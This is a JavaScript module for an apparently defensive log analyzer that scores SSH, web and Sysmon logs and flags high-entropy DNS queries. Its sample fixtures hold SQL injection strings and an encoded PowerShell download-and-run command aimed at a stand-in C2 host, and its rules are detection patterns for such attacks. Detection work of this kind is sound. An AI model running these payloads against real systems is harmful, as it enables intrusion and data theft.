// src/analyzer.js

export const SAMPLE_LOGS = {
  sshBruteForce: `2026-12-22 10:12:01 srv-prod sshd[4821]: Failed password for invalid user admin from 185.220.101.4 port 54211 ssh2
2026-12-22 10:12:03 srv-prod sshd[4821]: Failed password for invalid user root from 185.220.101.4 port 54214 ssh2
2026-12-22 10:12:05 srv-prod sshd[4822]: Failed password for root from 185.220.101.4 port 54219 ssh2
2026-12-22 10:12:07 srv-prod sshd[4823]: Failed password for invalid user test from 185.220.101.4 port 54225 ssh2
2026-12-22 10:12:10 srv-prod sshd[4824]: Failed password for root from 185.220.101.4 port 54230 ssh2
2026-12-22 10:12:15 srv-prod sshd[4825]: Accepted password for deploy from 10.0.0.14 port 49102 ssh2`,

  sqlInjection: `192.168.1.50 - - [22/Dec/2026:10:20:11 +0530] "GET /index.html HTTP/1.1" 200 1024
203.0.113.45 - - [22/Dec/2026:10:20:14 +0530] "GET /search?q=1' OR '1'='1 HTTP/1.1" 500 512
203.0.113.45 - - [22/Dec/2026:10:20:16 +0530] "GET /users?id=1 UNION SELECT username,password FROM users-- HTTP/1.1" 200 4096
203.0.113.45 - - [22/Dec/2026:10:20:18 +0530] "GET /api/data?filter=1; DROP TABLE sessions-- HTTP/1.1" 403 128`,

  powershellExec: `2026-12-22 10:30:02 WIN-HOST01 Sysmon: Process Create - C:\\Windows\\System32\\cmd.exe /c whoami
2026-12-22 10:30:05 WIN-HOST01 Sysmon: Process Create - powershell.exe -NoP -NonI -W Hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AZQB2AGkAbC1jMi54eXovcGF5bG9hZC5wczEnKQ==
2026-12-22 10:30:09 WIN-HOST01 Firewall: Outbound connection allowed to 45.134.26.78:4444 (evil-c2.xyz)`,
};

export const SAMPLE_DNS = [
  "google.com",
  "api.github.com",
  "cdn.cloudflare.net",
  "aGVsbG8td29ybGQtc2VjcmV0LWRhdGEtZXhmaWw.tunnel.attacker.xyz",
  "x9k2m8p4q7r1s5t3v6w0z2a4b6c8d0e2.c2-dns.bad",
  "login.microsoftonline.com",
  "9f86d081884c7d659a2feaa0c55ad015a3bf4f1b.exfil-log.org",
  "mail.yahoo.com",
].join("\n");

const RULES = [
  {
    id: "ssh-brute",
    name: "SSH Brute Force / Failed Auth",
    regex: /failed password|authentication failure|invalid user/i,
    severity: "High",
    points: 18,
    remediation: "Block offending source IP on the firewall/fail2ban, disable root SSH login, and enforce SSH key-based authentication.",
  },
  {
    id: "sqli",
    name: "SQL Injection Attempt",
    regex: /(union\s+select|or\s+'?1'?\s*=\s*'?1|drop\s+table|;--|select\s+.*\s+from)/i,
    severity: "Critical",
    points: 35,
    remediation: "Patch endpoint with parameterized queries/prepared statements, block source IP at the WAF, and audit database logs for unauthorized access.",
  },
  {
    id: "ps-enc",
    name: "Suspicious Encoded PowerShell / LOLBin",
    regex: /(powershell.*(-enc|-encodedcommand|-w\s+hidden)|iex\s*\(|downloadstring)/i,
    severity: "Critical",
    points: 40,
    remediation: "Isolate the affected host immediately, decode the Base64 payload in a sandbox, check persistence mechanisms, and rotate credentials.",
  },
  {
    id: "c2-port",
    name: "Suspicious Outbound C2 / High-Risk Port",
    regex: /(:4444|:1337|:6667|outbound connection.*evil|beacon)/i,
    severity: "High",
    points: 28,
    remediation: "Terminate the suspicious process, sinkhole the destination domain/IP, and inspect network packet captures for exfiltration.",
  },
  {
    id: "recon",
    name: "Host Reconnaissance Command",
    regex: /(cmd\.exe\s+\/c\s+whoami|net\s+user|nmap|dir\s+\/s)/i,
    severity: "Medium",
    points: 12,
    remediation: "Verify whether the command was run by an authorized administrator; if not, investigate parent process tree for initial access.",
  },
];

export function analyzeLogs(rawText) {
  const lines = rawText
    .split(/\r?\n/)
    .map((l) => l.trim())
    .filter(Boolean);

  const findings = [];
  const ips = new Set();
  const domains = new Set();
  const remediations = new Set();
  let totalScore = 0;

  const ipRegex = /\b(?:\d{1,3}\.){3}\d{1,3}\b/g;
  const domainRegex = /\b[a-z0-9-]+(?:\.[a-z0-9-]+)*\.(?:xyz|bad|top|ru|cn|com|net|org|io)\b/gi;

  lines.forEach((line, index) => {
    const matchedIPs = line.match(ipRegex) || [];
    matchedIPs.forEach((ip) => ips.add(ip));

    const matchedDomains = line.match(domainRegex) || [];
    matchedDomains.forEach((d) => domains.add(d.toLowerCase()));

    let matchedRule = false;
    RULES.forEach((rule) => {
      if (rule.regex.test(line)) {
        matchedRule = true;
        totalScore += rule.points;
        remediations.add(rule.remediation);
        findings.push({
          id: `${index}-${rule.id}`,
          lineNum: index + 1,
          ruleName: rule.name,
          severity: rule.severity,
          raw: line,
        });
      }
    });

    if (!matchedRule && /403|500|denied|error/i.test(line)) {
      totalScore += 5;
      findings.push({
        id: `${index}-anomaly`,
        lineNum: index + 1,
        ruleName: "HTTP/System Error Anomaly",
        severity: "Low",
        raw: line,
      });
    }
  });

  const riskScore = Math.min(100, totalScore);
  let overallSeverity = "Low";
  if (riskScore >= 75) overallSeverity = "Critical";
  else if (riskScore >= 45) overallSeverity = "High";
  else if (riskScore >= 20) overallSeverity = "Medium";

  return {
    totalLines: lines.length,
    findings,
    riskScore,
    overallSeverity,
    iocs: {
      ips: Array.from(ips),
      domains: Array.from(domains),
    },
    remediations: Array.from(remediations),
  };
}

export function calculateShannonEntropy(str) {
  if (!str) return 0;
  const freq = {};
  for (const ch of str) {
    freq[ch] = (freq[ch] || 0) + 1;
  }
  const len = str.length;
  let entropy = 0;
  for (const ch in freq) {
    const p = freq[ch] / len;
    entropy -= p * Math.log2(p);
  }
  return Number(entropy.toFixed(3));
}

export function analyzeDnsQueries(rawText) {
  const queries = rawText
    .split(/\r?\n/)
    .map((q) => q.trim().toLowerCase())
    .filter(Boolean);

  return queries.map((domain, idx) => {
    const parts = domain.split(".");
    const label = parts.length > 2 ? parts.slice(0, -2).join(".") : parts[0];
    const entropy = calculateShannonEntropy(label);
    const length = label.length;

    let status = "Safe";
    let reason = "Normal entropy and subdomain length.";

    if (entropy >= 4.0 || length >= 32) {
      status = "Critical";
      reason =
        entropy >= 4.0 && length >= 32
          ? "Very high entropy + long subdomain (strong Base64/Hex exfiltration signal)."
          : entropy >= 4.0
          ? "Random/encrypted character distribution detected."
          : "Unusually long subdomain label (>32 chars).";
    } else if (entropy >= 3.4 || length >= 20) {
      status = "Suspicious";
      reason = "Moderately elevated entropy or subdomain length — monitor query volume.";
    }

    return {
      id: `${idx}-${domain}`,
      domain,
      label,
      length,
      entropy,
      status,
      reason,
    };
  });
}